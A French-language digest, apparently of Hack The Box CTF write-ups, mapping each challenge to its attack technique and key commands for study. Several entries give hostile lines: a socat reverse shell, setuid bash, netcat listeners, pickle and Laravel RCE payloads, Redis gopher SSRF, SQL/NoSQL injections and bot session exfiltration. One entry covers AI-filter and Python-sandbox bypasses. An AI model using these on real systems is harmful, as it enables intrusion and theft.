- **Crypto / inversion** : script Python de chiffrement fourni avec sortie à déchiffrer, agent ou code C à transposer → réimplémenter l’inverse en local, reconstituer les flux avec `pwn.b64d` puis rejouer sur l’instance distante (`python3 solve.py`) — *CryptOfTheUndead, Hack The Box — Crypto Challenge: Dynastic Writeup, Down the Rabinhole, Elliptic Labyrinth, Fast Carmichael, Fibopadcci, Find Marher's Secret, How The Columns Have Turned, Iced Tea, Living with Elegance, Mayday Mayday, Mind In The Clouds, MSS, One Step Closer, Partial Tenacity, Perfect Synchronization, ElElGamal, Inside The Matrix*.
- **Crypto / clé réutilisée** : interface web à analyser sous Burp + binaire à désassembler sous Ghidra → repérer la réutilisation de clé et rejouer le chiffrement affaibli — *Cryptohorrific: Hack The Box Challenge Writeup*.
- **Injection d’arguments** : paramètre utilisateur concaténé dans une commande `curl` avec `--proto =http,https -sSL` → injecter une option ou une URL plutôt qu’un shell (`curl --proto '<REDACTED>'`) — *CurlAsAService*.
- **Triage** : entrées sans signal exploitable dans le condensé → écarter immédiatement et concentrer le temps sur les lotissements suivants — *Curse Breaker, Deterministic, Diogenes' Rage, Distract and Destroy, Easy Phish, emoji voting, Flag Command, FlagCasino, Forest, Full Stack Conf, Funds Secured, Hack The Box Cat Challenge Write-Up, Hack The Box | Cyber Apocalypse CTF 2025 - OSINT Writeup, HackTheBox Event Horizon (Forensics Challenge) Writeup, HackTheBox: Misc Challenge, misDIRection Walkthrough, Homomurphy's Law, HTB Cyber Apocalypse 2023: Owning Smart Contracts — Art of Deception, Image Processing 101, Infiltration, Insider, Logger, Lucky Faucet, LunaCrypt, Man In The Middle, Missing in Action, Money Flowz, Optimus Prime, Photon Lockdown*.
- **Bot / injection HTML** : bot posant un JWT dans la session et visitant la page, ou action sensible réservée au bot → injecter un script ou une requête CSRF dans le champ `name`, puis exfiltrer la session vers un serveur local — *Cursed Secret Party, OnlyHacks, PumpkinSpice*.
- **Stéganographie / décodage en chaîne** : chaîne de 32 hexadécimaux dans les chaînes imprimables d’une image, métadonnées lisibles ou suite de termes binaires → `strings`, `exiftool <fichier>`, cracker le condensé, concaténer les couches Base64 et convertir en hexadécimal avec Python — *Da Vinci, Hackerman, ExploitedStream, fs0ciety, Milkshake*.
- **Hardware / signaux** : capture d’événements USB ou fichier SAL soumis à un analyseur → parser les événements ou la forme d’onde série en Python — *Deadly Arthropod, Hack The Box — Hardware Challenge: Debug Writeup*.
- **Reverse / chaînes et paquets** : binaire non stripé, firmware, script Python emballé ou petit script retrouvé en clair → `strings` puis `pyinstxtractor.py` + `pycdc` en Docker, `[BitConverter]::ToString` pour la signature, Ghidra pour les références — *Debugging Interface challenge hack the box walk-through, Hissss, POOF, Graverobber, Pusheen Loves Graphs, Hack The Box — Reversing Challenge: LootStash, IRCware, Mini Line*.
- **JWT / alg:none** : secret de signature aléatoire mais comportement dépendant de l’algorithme → forger un JWT en `alg:none`, modifier l’identifiant, poser la session puis enchaîner sur une SSTI — *Didactic Octo Paddles*.
- **Hash maison** : source Python annonçant SHA-256 mais concaténant le message au hash → exploiter la construction pour allonger le message et forger la signature — *Digital Safety Annex*.
- **Forensics / EVTX** : journaux clients SMB `Microsoft-Windows-SMBClient%4*.evtx` → parser et chercher les traces d’exécution (`chainsaw search mimikatz -i evtx_attack_samples/`) — *Downgrade, Packet Cyclone*.
- **Heap pwn** : débogage sous GDB avec structures visibles sur le tas → unsafe unlink pour chevauchement de chunks puis tcache poisoning, leak glibc et heap — *Dream Diary: Chapter 3*.
- **XPath injection** : source Flask concaténant l’entrée dans une requête XPath et document XML scindé → injecter une condition XPath pour reconstituer la valeur — *E.Tree*.
- **Packing** : binaire annonçant UPX 4.0.2 → déballer avant analyse (`upx -d <binaire>`) — *Eat the Cake!*.
- **Automatisation** : extraction manuelle répétitive sur sortie texte → script Python qui parse, calcule et renvoie la réponse — *Ebola Virus, Golfer - Part 1, Gonna-Lift-Em-All*.
- **MD5 interactif** : serveur renvoie une chaîne à hacher et pose une session → automate `requests` qui lit, calcule le MD5 et POSTe la réponse — *Emdee five for life*.
- **Base64 custom** : bits regroupés par 6 mais alphabet différent du Base64 standard → reconstruire l’alphabet depuis le binaire et décoder (`p64` pour les blocs) — *Encryption Bot*.
- **SQLite** : base `DoNotTouch` non protégée → ouvrir et lister les tables (`sqlite3 DoNotTouch '.tables'`) — *Eternal Loop*.
- **SSRF** : blacklist de mots dans une API d’évaluation → contourner le filtre et requêter le service interne (`curl http://<REDACTED>:1337/api/evaluate`) — *ExpressionalRebel*.
- **Persistance** : script qui vérifie des valeurs machine, télécharge une charge puis enregistre un service → décoder la chaîne Base64 et reconstituer le service — *Extraterrestrial Persistence*.
- **Overflow / WordPress** : erreur OVERFLOW puis volumineuse chaîne Base64 décodée vers `wp-config-docker.php` → inspecter la configuration extraite — *Fake News*.
- **Parseur de positions** : challenge basé sur des positions d’échecs FEN ou des coordonnées de grille → implémenter le parseur et simuler les déplacements en Python — *Fentastic Moves, Path of Survival*.
- **Patch binaire** : comparaison de secret ou contrôle infranchissable dans un binaire → `chmod +x`, lancer sous GDB et inverser le saut conditionnel — *Find The Easy Pass, Impossible Password*.
- **Pwn guidé** : série de binaires d’exploitation avec script GDB et exploit final fournis → reproduire la chaîne d’exploit Python et valider chaque étape — *Fleet Management, Blacksmith, HTB Console, Entity, Leet Test, Format, Bat Computer, Space pirate: Retribution, No Return, Spooky Time, Shooting star, Great Old Talisman*.
- **XOR simple** : source Python réduisant la procédure à un XOR → traduire l’opération en script (`from pwn import xor`) — *Flippin Bank*.
- **Macros / OLE** : document VBA avec chaînes hexadécimales concaténées ou PowerShell encodé → `olevba`, réassembler en Python puis décoder le Base64 — *Free Services, Halloween Invitation, Lure*.
- **IA / sandbox** : lab annoncé comme contournement d’IA ou exécution Python restreinte → tester des entrées adverses et passer par les globals autorisés pour sortir du contrôle — *FullHouse (Lab), Locked Away*.
- **Toolchain / imprimante** : service détecté comme imprimante parlant PostScript/PJL ou projet fournissant `avr-gcc` → lancer un conteneur Python 2.7 pour dialoguer en PJL et utiliser le compilateur pour le firmware (`nmap -sV <REDACTED>`) — *Gawk, Hubbub*.
- **SSTI / exfiltration** : template injectable côté serveur → envoyer un payload de rendu et collecter le résultat sur un serveur HTTP local — *GhostlyTemplates*.
- **Prototype pollution** : moteur de template acceptant du JSON imbriqué → injecter `__proto__.block` pour modifier l’AST puis exécuter du code serveur via `child_process` — *Gunship*.
- **Smart contracts** : contrat avec `upgradeToAndCall`, vérifications `owner` et signature préfixée `\x19Ethereum Signed Message:\n32` → écrire un contrat d’exploitation qui initialise l’implémentation — *Hack The Box University CTF 2024 Blockchain Challenges Writeup*.
- **Bypass multi-étapes** : première authentification contournable puis secret demandé à l’étape suivante → enchaîner l’appel de la méthode 2 après le bypass pour lire la clé — *Hack The Box Writeup— Bypass*.
- **Corrélation de logs** : question sur le serveur SSH et son port → croiser journaux SSH et historique shell (`sshd` logs + `history`) — *Hack The Box — Forensics: An Unusual Sighting Writeup*.
- **Archive protégée** : bloc Base64 en fin de sortie → décoder vers une archive ZIP puis ouvrir avec le secret fourni (`unzip -P <REDACTED> <archive>`) — *Hack The Box — Forensics: Phreaky Writeup*.
- **Stack overflow** : programme demandant une entrée courte → envoyer un motif de débordement avec `pwn` et contrôler le retour (`payload = b'A'*32 + b'B'*8 + b'C'*8; r.sendline(payload)`) — *Hack The Box — Pwn Challenge: Getting Started*.
- **ret2fonction** : fonction `escape_plan` présente dans le binaire → récupérer son adresse puis écraser le retour avec un saut via la BSS (`objdump -d ./labyrinth | grep escape`) — *Hack The Box — Pwn Challenge: Labyrinth Writeup*.
- **ret2dlresolve** : binaire sans sortie utile et offset de retour inconnu → générer un motif de 1024 octets sous GDB puis construire une chaîne ROP de résolution dynamique — *Hack The Box — Pwn Challenge: Void Writeup*.
- **Velocity SSTI** : paramètre traduit puis rendu par Apache Velocity 1.7 → injecter un payload de template, l’encoder avec Ctrl+U dans Burp puis exécuter `ls` et lire le fichier cible — *Hack The Box — Web Challenge: Labyrinth Linguist Writeup*.
- **Command injection** : paramètre d’URL ajouté directement à une commande → tester `;ls` puis remplacer par la lecture du fichier cible — *Hack The Box — Web Challenge: TimeKORP Writeup*.
- **Webshell** : page `upload.aspx` acceptant un fichier client → identifier le webshell déposé et suivre le reverse shell dans les journaux (`nc <REDACTED> <PORT>`) — *HackTheBox Chase (Forensics Challenge) Writeup*.
- **Memory forensics** : image mémoire à analyser → suivre la feuille Volatility (`volatility -f <image> <plugin>`) puis décoder le blob Base64 obtenu — *HackTheBox Export (Forensics Challenge) Writeup*.
- **Template distant** : formulaire acceptant une URL de template à rendre → fournir un template contrôlé et exploiter le rendu côté serveur — *HackTheBox RenderQuest*.
- **Fuite Git** : dépôt `.git` accessible et historique contenant une ancienne clé → parcourir `git log`, `git show` et `git diff`, puis décoder la valeur `<REDACTED>` — *HackTheBox: Forensics Challenge, Illumination Walkthrough*.
- **Hash Python** : service utilisant le `hash()` natif de Python pour signer des fichiers → prédire la valeur hachée et rejouer le flux upload/signature — *Hash the Filesystem*.
- **SSRF / profil** : source Flask blacklistant certains motifs d’URL → contourner le filtre, modifier le compte via requête interne puis se reconnecter pour rafraîchir la session — *HauntMart*.
- **Anti-debug** : clé acceptée sous GDB mais refusée hors débogueur → lire le début de l’assembly, identifier le test anti-debug et le patcher — *Headache*.
- **Heap avancé** : structures du tas inspectées sous GDB et taille entrée pouvant déborder → combiner overflow entier et corruption de chunks dans l’exploit Python final — *Hellhound, Old Bridge, Trick or Deal, Space, Spellbook, Sacred Scrolls: Revenge, Optimistic, PwnShop, CRSid, Finale, Nightmare, Math Door, Control Room, FileStorage, Auth-or-out, echoland, Robot Factory, Bon-nie-appetit, knote*.
- **Liste blanche cachée** : requête Burp Repeater minimale avec une variable de commandes → modifier cette variable pour ajouter un caractère à la liste autorisée puis exécuter une commande — *Hidden Path*.
- **Table de vérité** : service renvoyant des blocs de 7 bits pour une entrée de 4 bits → construire la table de correspondance en Python puis générer l’entrée inverse — *HM74*.
- **SQLi / update** : formulaire de login Flask construisant une requête SQL par concaténation → injecter dans le nom d’utilisateur pour écraser le hash de l’authentification (`hashlib.md5(...)`) — *Horror Feeds*.
- **Fingerprinting** : requêtes capturées montrant `Werkzeug/3.0.1 Python/3.11.6` → identifier le framework et cibler les endpoints Flask déduits — *HTBank*.
- **XOR + GDB** : binaire à clé XOR et contrôle dynamique → combiner `pwn.xor` et points d’arrêt GDB pour extraire les valeurs intermédiaires — *Hunting License*.
- **Preuve de hash** : script de build Docker ou serveur exigeant un SHA256 avant de délivrer une donnée → recalculer la valeur attendue depuis les fichiers de build, automatiser la preuve via nonce puis exploiter les informations renvoyées — *hybrid unifier, Interception*.
- **Padding oracle** : session chiffrée en Base64 encodé URL, modification du dernier octet observable, taille dépendant du nom → écrire la fonction oracle puis forger une session privilégiée (`python3 oracle.py`) — *I know Mag1k*.
- **Merkle** : service fournissant des nœuds et un root hash → recalculer `sha256(child1 + child2)` de niveau en niveau et comparer avec `pwn` (`h(r[i] + r[i+1])`) — *I'm gRoot*.
- **Python 2 long** : sortie binaire à traiter comme Base64 puis comme entier long → décoder et supprimer le `L` final (`strip('L')`) — *Infinite Descent*.
- **Knapsack / réseaux** : source Python chiffrant avec un sac à dos → réduire le problème à un réseau et résoudre avec SageMath — *Infinite Knapsack*.
- **Primitives pwn** : valeurs hexadécimales ou paquets à reconstruire → utiliser `pwn.unhex`, `pwn.xor`, `p8/p16/p32/p64` directement dans le REPL — *Initialization, Multipage Recyclings, Nuclear Sale, Ouija*.
- **JWT forgé** : bibliothèque JWT côté serveur avec clé connue du source → fabriquer un jeton avec le rôle voulu puis le poser en session — *Insomnia*.
- **SQLi SQLite** : champ email validé mais en-têtes HTTP repris dans la requête → injecter via l’en-tête dans Burp Repeater et écrire un fichier interprétable par PHP — *Intergalactic Post*.
- **C2 / PowerShell** : capture Wireshark contenant un script PowerShell avec clé et IV AES → extraire le flux, décrypter le Base64 et écrire le PE obtenu (`with open('payload.bin','rb')`) — *Interstellar C2*.
- **Chaînage de blocs** : chaque bloc chiffré dépend du hash SHA256 du précédent → démarrer avec la graine connue puis itérer la décryption — *Jenny From The Block*.
- **Code injection JS** : calculateur évaluant une expression fournie → soumettre une expression qui exécute du code au lieu de calculer — *jscalc*.
- **Type juggling** : comparaison lâche empêchant l’accès à une ressource → passer un tableau ou une valeur de type inattendu pour rendre la comparaison vraie — *Juggling facts*.
- **RC4 imbriqué** : chaîne Base64 utilisant l’alphabet URL-safe puis RC4 → décoder l’URL-safe puis déchiffrer avec la clé déduite du source — *Keep Tryin'*.
- **sqlmap / hash** : formulaire POST avec marqueur personnalisé → lancer sqlmap avec le marqueur, extraire le hash bcrypt `<REDACTED>` puis le casser hors ligne — *KORP Terminal*.
- **XSS / session** : jeton décodable transporté par la session et champ HTML injectable → exfiltrer le jeton de session d’un bot puis remplacer la valeur dans le navigateur — *Kryptos Support*.
- **NoSQLi** : authentification comparant directement un objet ou endpoint NoSQL filtrant un champ → injecter `$ne` pour bypasser l’accès ou `$regex` pour élargir la sélection — *Lazy Ballot, NeoVault*.
- **CVE mail** : formulaire d’envoi d’email version PHPMailer vulnérable → placer le payload d’injection d’en-têtes dans le champ email (CVE-2016-10033, CVE-2016-10045) — *Letter Dispair*.
- **RCE simple** : champ destiné à une requête réseau concaténé à une commande shell → tester un séparateur puis lire le fichier cible sur le serveur — *looking glass*.
- **RSA / oracle** : chiffrement RSA avec modulus court ou oracle de déchiffrement → factoriser, reconstruire l’exposant ou interroger l’oracle et recomposer le message — *Lost Modulus, Lost Modulus Again, Oracle Leaks*.
- **Interpolation sans guillemets** : payload placé entre double guillemets mais guillemets interdits → utiliser une interpolation de chaîne ou une concaténation alternative pour injecter — *LoveTok*.
- **Morse** : sortie en points et tirets sur plusieurs lignes → automatiser la conversion avec un dictionnaire Python — *M0rsarchive*.
- **Exfiltration HTTP** : fichier à faire sortir d’un environnement → lancer un serveur HTTP Python et récupérer le fichier sur le port choisi — *MarketDump*.
- **Bitmaps** : fichier contenant des images bitmap imbriquées → utiliser le script Python d’extraction dans un conteneur Docker pour éviter l’installation de la suite — *No Place To Hide*.
- **Distinction hash / aléatoire** : serveur demandant si la sortie vient d’un hash ou du hasard → écrire un PoC Python qui reproduit les deux générateurs et compare — *Not that random*.
- **Traversée + SQLi** : filtre supprimant une chaîne par une chaîne vide, endpoint de téléchargement de fichiers et login MD5 → contourner le filtre, faire du traversal et injecter en SQL — *Orbital*.
- **Mutation de requête** : inscription capturée dans Burp puis paramètre modifiable → rejouer la requête avec la mutation voulue et conserver l’en-tête de session — *Passman*.
- **SSRF redirection** : CVE-2022-35583 et filtre d’URL → passer par une redirection pour atteindre la ressource interne — *PDFy*.
- **Couches Docker** : image distante à inspecter → `docker pull` puis examiner chaque couche pour récupérer les fichiers supprimés — *Peel Back The Layers*.
- **SSRF multi-protocoles** : injection de commande plus accès à services internes → tester le protocole Gopher pour parler MongoDB, la syntaxe Cypher pour Neo4j et exfiltrer vers un serveur contrôlé — *Percetron*.
- **Persistance WMI** : plusieurs Base64 à concaténer puis à décompresser → lire la propriété de classe WMI exécutée par réflexion — *Perseverance*.
- **Pickle** : désérialisation Python dépendant d’une version précise → lancer un conteneur avec cette version (`python:X`, `apk add socat`) et construire le gadget — *Pickle Panic*.
- **Haskell → Python** : script Haskell fourni → exécuter l’image Docker officielle puis traduire la logique en Python — *Potion Master*.
- **Hash length extension** : session de la forme `donnees.<REDACTED>` avec AES utilisé comme fonction de hash → exploiter la concaténation des paramètres de requête pour forger une signature valide — *Protein Cookies 2*.
- **CSRF header** : application Flask protégée par un en-tête CSRF personnalisé → fournir ou contourner cet en-tête dans la requête rejouée — *ProxyAsAService*.
- **Courbes / SageMath** : serveur basé sur des points quadratiques sur courbe → traduire l’opération avec les fonctions SageMath et résoudre — *Quadratic Points*.
- **OSINT / API** : flux publics récupérés avec un jeton `<REDACTED>` puis réduits à un condensé MD5 → exporter les éléments vers Python et chercher un pré-image — *Monstrosity*.
- **Traversée via export** : endpoint SVG→PNG capturé dans Burp avec des dépendances de session → modifier le chemin du paramètre d’export pour lire un fichier arbitraire — *Mutation Lab*.
- **CRLF + SSTI Ruby** : RegEx n’acceptant que lettres, chiffres et espaces → insérer une nouvelle ligne encodée `%0a` puis placer un payload de template Ruby — *Neonify*.
- **Quantum Artifact** : source Python fournie qui encode le flag → recopier chaque fonction d'encodage dans un script inverse et applicant la chaîne inverse à la sortie (`python3 solve.py`).
- **Query + Urgent** : sortie Base64 contenant un JSON, ou pièce jointe avec `Content-Transfer-Encoding: base64` → `base64.b64decode()` / `base64 -d` puis réutiliser le champ obtenu comme payload de requête ; pour l'e-mail décoder la seconde pièce jointe.
- **Questionnaire** : quiz « buffer overflow » avec champ `Enter payload here` → nommer la fonction non sûre (ex. `strcpy`/`fprintf`) et calculer la taille du buffer en hexadécimal, puis soumettre les deux réponses.
- **Ransom** : script d'exploit qui importe `p64, p16` → empaqueter décalages et adresses avec `from pwn import p64, p16` avant l'envoi.
- **read before you sign + secure source** : JWT à signature asymétrique ECDSA, rôle modifiable, CVE-2022-21449 ou nonce issu de `random` (MT19937) → envoyer une signature « psychic » avec `r=0, s=0`, ou reconstruire les nonce réutilisés et la clé privée puis resigner le token (valeur <REDACTED>).
- **Rebuilding** : chaîne `..humans.GCC: (U` dans les strings et crash contrôlé → `gdb ./rebuilding` puis `run $(python3 -c 'print("A"*32)')`, lire le registre fautif pour reconstruire l'entrée attendue.
- **Red Island + TrapTrack** : SSRF vers le port 1337, changement de schéma, endpoint AJAX de health-check → tester `file://`, `gopher://`, `dict://`, transformer le SSRF en lecture de fichiers, puis parler à Redis avec `curl 'gopher://<REDACTED>:6379/_HSET%20%22jobs%22%20%22test%22%20%22ssrf%22'` et `HGET` ; l'évasion Lua CVE-2022-0543 complète la chaîne, un job Redis peut exfiltrer la sortie encodée vers <REDACTED>.
- **Red Miners** : script volumineux avec chaînes Base64 et chemins de persistance (`/root/.ssh/authorized_keys`, `.git/kthreaddw`, `/tmp/.ssh/redis.sh`) → `strings <script> | grep -E '[A-Za-z0-9+/]{40,}'` puis `base64 -d` sur chaque candidat et reconstituer les fragments ainsi que les commandes yum/apt.
- **Reg** : stack non exécutable et buffer overflow classique → calculer l'offset sous GDB en injectant la sortie Python (`python3 -c 'print("A"*offset)'`) dans le processus débogué, puis construire une ROP avec pwntools au lieu de shellcode sur la stack.
- **Relic Maps + Reminiscent** : commentaire Base64 volumineux et doubles couches Base64 avec PowerShell `$payload` → `python3 -c 'from base64 import b64decode; print(b64decode(open("doc").read()))'`, seconde passe de décodage, puis déchiffrer comme un `TransformFinalBlock` / `[Convert]::FromBase64String`.
- **Replacement** : C, C++, Python et Rust autorisés → implémenter la même fonction de remplacement dans les quatre langages et comparer les sorties pour valider le résultat.
- **ReRop** : débordement de buffer et gadgets à identifier → `ROPgadget --binary <binaire>` puis reconstruire la chaîne dans un script Python et vérifier l'enchaînement des adresses.
- **RiseFromTheDead + Sekure Decrypt** : permutation flag↔octets sur le heap, clé AES issue des variables d'environnement, core dump sans `/proc/<pid>/maps`, GDB en mismatch de versions → poser un faux flag, poser les breakpoints, puis `from pwn import Corefile` pour lire heap et strings du core et inverser la permutation / extraire la clé.
- **RLotto** : script `#!/usr/bin/env python3` et tirage → lire la génération des nombres, reproduire la graine dans Python et prédire la suite.
- **Rookie Mistake + sekur julius + SPG + sugar free candies** : chacun fournit le source Python du chiffrement → relever opérations, clé et état puis écrire l'inverse en Python et le valider sur un plaintext connu avant d'appliquer au flag.
- **Roulette** : code Python 2 et PRNG MT19937 de `random` → porter en Python 3 (`xrange`→`range`, `/`→`//`), exprimer les tirages mathématiquement et reconstruire l'état du PRNG.
- **RsaCtfTool + TwoForOne + Weak RSA** : paramètres `n,e,c` inspectables ou deux clés publiques quasi identiques → parser en Python, tester `math.gcd(n1, n2)` pour factoriser, puis reconstruire `d` et déchiffrer par `pow(c, d, n)`.
- **Russian Roulette** : deux ports sur un seul docker, artifact hashé, contrat conditionné par `hash(bloc précédent) % 10` → `python3 -m venv venv`, appeler le contrat avec web3.py en bouclant sur les blocs, et joindre le service via `nc -n -v <REDACTED> <port>`.
- **sanitize** : requête SQL dont une simple quote sort du contexte → injecter `' OR 1=1 -- -` ou un `UNION` directement dans le champ et lire les lignes renvoyées.
- **Saturn** : source Flask fourni, `SafeURL-Python`, TOCTOU → exploiter la fenêtre entre validation de l'URL et requête effective pour atteindre une ressource interne via SSRF.
- **Scripts and Formulas** : VBS avec fonction de déobfuscation, payload PowerShell Base64/XOR, URL décodée et cellule de tableur → identifier le nom de la fonction, lire la cellule indiquée, appliquer `frombase64string($payload)` puis retrouver la clé XOR du shellcode.
- **SecretRezipe** : ZIP LZW dont la taille dépend des répétitions → proposer des candidats caractère par caractère et comparer les tailles produites par `zlib.compress` pour deviner la chaîne.
- **Secure Signing + Waiting List** : service « unbreakable hash » et signature SHA1 avec matrice de substitution → générer la matrice en Python, chercher l'entrée dont le hash tombe sur la valeur cible et soumettre cette valeur signée.
- **Secured Transfer** : OpenSSL chiffrement/déchiffrement de fichiers et valeurs en ordre reverse → `int.from_bytes(valeur, 'little')` en Python puis réutiliser les paramètres OpenSSL pour déchiffrer.
- **Spooky RSA + Verilicious** : source Python de chiffrement et génération de clés via `openssl rsa -in privkey.pem -pubout -out pubkey.pem` → générer la paire avec OpenSSL, lire les paramètres en Python et porter les calculs RSA (`pow`) pour inverser le chiffrement.
- **Sigma Technology** : modèle chargé par un script Python de classification d'images → lire labels et seuil de confiance puis fabriquer l'image qui fait basculer la classe attendue.
- **Signing Factory** : token signé par compte et captcha « compute the hash(N) » → répondre par le hash de N, demander le token du compte visé puis le présenter à la vérification (valeurs <REDACTED>).
- **signup** : signature SHA512 et système d'équations à partir d'un fichier parsé → parser le fichier en Python, résoudre les équations puis calculer la signature valide.
- **Slippy + Testimonial** : upload ZIP avec `../` puis écriture du témoignage et `strings.ReplaceAll` en Go → créer une archive dont le membre est un chemin traversant, vérifier le fichier écrit, puis envoyer un payload SSTI Flask pour obtenir un RCE.
- **Snakecode** : `chall.pyc: python 2.7 byte-compiled` → `docker run -v "$PWD":/ctf -it python:2.7 bash` puis exécuter ou décompiler `chall.py` dans le conteneur.
- **Space pirate: Entrypoint** (challenges et pwn) : binaire sans protections, shellcode sur la stack, segfault → mesurer l'offset et l'espace de stack sous GDB puis envoyer le shellcode avec `pwntools`/`shellcraft`, d'abord en local.
- **Space Pirates** : source Python avec calculs → recopier les calculs dans un script de résolution et itérer jusqu'à l'entrée acceptée.
- **Spellbound Servants** : cookie Flask sérialisé en Base64 puis `pickle.loads` → `import base64, pickle` et classe avec `__reduce__` exécutant une commande, encoder et remplacer la valeur du cookie (<REDACTED>).
- **SpellBrewery** : ELF qui charge une DLL Windows et listes visibles dans les strings → `strings <elf> | grep -i '\.dll'`, extraire la DLL et reproduire le calcul des listes en Python.
- **Spiky Tamagotchi** : prepared statements, regex à contourner, injection JS dans une URL d'image et code Less.js → capturer deux requêtes dans Burp, ajouter les caractères qui cassent la regex, puis injecter le payload JS déclenchant la commande.
- **Spookifier + Templated** : template Flask évalué côté serveur → confirmer avec une expression arithmétique dans le champ réfléchi puis passer au payload SSTI d'exécution de commande.
- **SpookTastic + Spybug** : réflexion XSS simple et endpoint `/agents/upload/:identifier/:token` avec upload WAV → placer un payload `<img src=x onerror=...>` dans le champ réfléchi ; pour Spybug fabriquer un WAV contenant les caractères de bypass de regex, intercepter l'upload avec Burp et calibrer en local sur le serveur Express.
- **SpookyPass** : binaire GCC 14.2.1 et comparaison de mot de passe dans une fonction externe → `ltrace ./spookypass` pour voir les appels à `strcmp`, ou poser un breakpoint GDB sur la fonction de comparaison.
- **Symbols** : script Python avec table de symboles → extraire le dictionnaire du source et appliquer la substitution inverse aux caractères chiffrés.
- **The Magic Informer** : cookie JWT dont seul le payload est décodé sans vérification de signature, plus upload et injection de commande → modifier le champ de rôle, réencoder en Base64, replacer le cookie (<REDACTED>), puis intercepter l'upload dans Burp et lire le fichier via LFI.
- **The Three-Eyed Oracle** : payload décalé par rapport à ce qu'attend l'oracle → décaler progressivement la charge (`payload = payload[1:]`) jusqu'à l'alignement accepté.
- **The Vault** : fonctions à remettre dans le bon ordre → poser un breakpoint GDB sur la fonction cible, lire les données en mémoire et reconstruire l'ordre d'appel.
- **Toxic** : cookie sérialisé avec `__reduce__` LFI, champs de longueur à ajuster, log `/var/log/nginx/access.log` → corriger les longueurs de la charge sérialisée, empoisonner le log avec `curl -A '<commande>' <REDACTED>/` puis inclure ce log par LFI.
- **Traces** : import `from pwn import unhex, xor` → appliquer `unhex()` puis `xor()` aux données reçues du serveur pour retrouver la valeur en clair.
- **Tree of Danger + Type Exception** : sandbox Python, filtre sur `_`, built-ins retirés, regex ancrée au début qui bloque les mots ≥4 caractères → contourner le filtre par concaténation/`getattr`, énumérer `__subclasses__()` d'un objet built-in, et placer le payload après un préfixe accepté en utilisant `type()` sur un objet existant.
- **Triangles** : CSV de valeurs et de coordonnées 2D → lire les CSV en Python, stocker les points comme `complex(x, y)` et calculer les distances euclidiennes.
- **Tsayaki + TurboCipher** : serveurs Python dont le source est fourni, protocole OTP à rejouer → reproduire côté client avec `pwn.remote()` et déduire la valeur suivante des réponses.
- **Twin Oracles** : deux serveurs de chiffrement jumeaux → interroger les deux oracles sur les mêmes entrées, comparer les sorties et combiner les équations pour retrouver la clé.
- **Userland City** : Laravel avec debug actif et CVE-2021-3129 → `phpggc --phar phar --fast-destruct -o ./exploit.phar monolog/rce1 system id` puis `python3 laravel-ignition-rce.py <REDACTED>` avec écoute `ncat -lnvp <port>`.
- **Valhalloween** : logs sysmon, MD5 d'un binaire, `schtasks.exe /Change /TN ...` → filtrer les événements par hash, retrouver le PID puis corréler la tâche planifiée et soumettre le hash à un moteur de renseignement.
- **Vault-breaker** : GDB et padding par octets nuls avant demande du flag chiffré → automatiser en Python l'envoi de chaque longueur de padding et collecter les réponses octet par octet.
- **Vitrium Stash** : DSA qui signe le message brut au lieu d'un digest SHA256 → exploiter la linéarité de la signature sans hachage pour forger le couple `(r, s)` sur le message cible en Python.
- **wafwaf** : injection SQL évidente et WAF dont la regex est construite dynamiquement puis qui décode le JSON si rien ne match → envelopper la payload dans un corps JSON, valider en time-based avec `curl <REDACTED>:<port> -d '<payload>'`, puis passer au UNION.
- **Walkie Hackie** : signal audio avec « Extract symbols » → récupérer les impulsions sous forme de bits puis convertir bits→hex avec un one-liner Python/Bash et décoder.
- **Watersnake** : CVE-2022-1471 (SnakeYAML) → envoyer une payload YAML avec gadget `!!javax.script.ScriptEngineManager`, exécuter la commande et confirmer via `nc -lnvp <port>`.
- **Weather App** : inscription possible, SQLi et CRLF/request splitting → injecter `\r\n` dans un en-tête ou un champ pour scinder la requête et contourner le filtre SQL.
- **WIDE** : binaire avec chaînes exploitables → `strings -a <fichier>`, isoler les chaînes de configuration puis reconstruire l'entrée attendue.
- **Wild Goose Hunt** : NoSQL MongoDB avec oracle connexion réussie/échec → envoyer `{"password":{"$regex":"<REDACTED>"},"username":"<REDACTED>"}` et extraire le secret caractère par caractère selon la réponse.
- **Wrong Spooky Season** : `socat TCP:<REDACTED>:1337 EXEC:sh`, `chmod +s /bin/bash` et section médiane encodée → récupérer le bloc via le shell, appliquer `base64 -d` sur la section médiane puis l'exécuter.
- **Zombie Rolled** : flag ≤64 octets et hash SHA256 connu avec approche lattice → construire un réseau dont les inconnues sont les octets du flag et la contrainte le hash, réduire avec LLL puis vérifier le candidat.
- **Groupe Zombiedote, Zombienator, Antidote, Dragon Army, Sound of Silence, Maze of Mist, Kernel Adventures, Lesson, Nowhere to go, Oxidized ROP, Pixel Audio, Hunting, Regularity, Picture Magic, Sick ROP, Dead or Alive, Fake Snake, Ancient Interface** : alarmes qui gênent GDB, crash à localiser, nombre négatif accepté → attacher GDB au processus Python, multiplier les alarmes pour trouver l'offset, entrer une valeur négative pour forcer l'overflow d'entier et compiler avec `gcc ancient_interface.c -lrt -no-pie -s -o anci`.
- **baby quick maffs + A Nightmare On Math Street** : script de chiffrement et sortie fournis, expression à ordre d'évaluation inversé → inverser les opérations arithmétiques dans `solve.py` avec un évaluateur sur pile appliquant les opérations en ordre inverse.
- **Groupe pwn Fleet Management, Blacksmith, HTB Console, Entity, Leet Test, Format, Bat Computer, Space pirate: Retribution, No Return, Spooky Time, Shooting star, Great Old Talisman** : binaires 64-bit avec canary, PIE/ASLR, ret2libc, heap, SROP, ret2reg, shellcode alphanumérique, Rust/Unicode → `checksec`, leak du canary, calcul de l'offset, `ROPgadget`/`one_gadget`, SROP pour le statique et caractères multi-octets pour modifier la variable locale Rust.
- **Space pirate: Going Deeper** : un seul octet de trop suffit à rediriger le flux → identifier l'octet à écraser sous GDB, convertir l'adresse en little-endian avec `p64()` et tester localement avant le distant.
- **Lacunes challenges** : titres seuls sans commande (SAW, Secure Digital, Shattered Tablet, Spooky License, Tear or Dear, Teleport, The Needle, The secret of a Queen, Trapped Source, Unique, Up a Stream, VHDLock, Widescreen, You Cant C Me) → ne pas inventer de technique : ouvrir le write-up source et n'extraire que les commandes réellement présentes.
- **Index Sherlocks et lacunes** : liens Blog/GitHub seuls (CrownJewel-1, Campfire-2, Einlansen, Fragility, TRACER, JenkreadD, JingleBell, Jinkies, LATUS, Lockpick 2.0, OpTinselTrace-1/2, Unit42) → utiliser ces dépôts comme sources de write-ups et appliquer la même règle : aucune commande, aucune déduction.
- **Logjammer** : règle de détection C2 = trafic interne vers l'externe → filtrer les logs de pare-feu sur les connexions outbound et identifier la source et le processus.
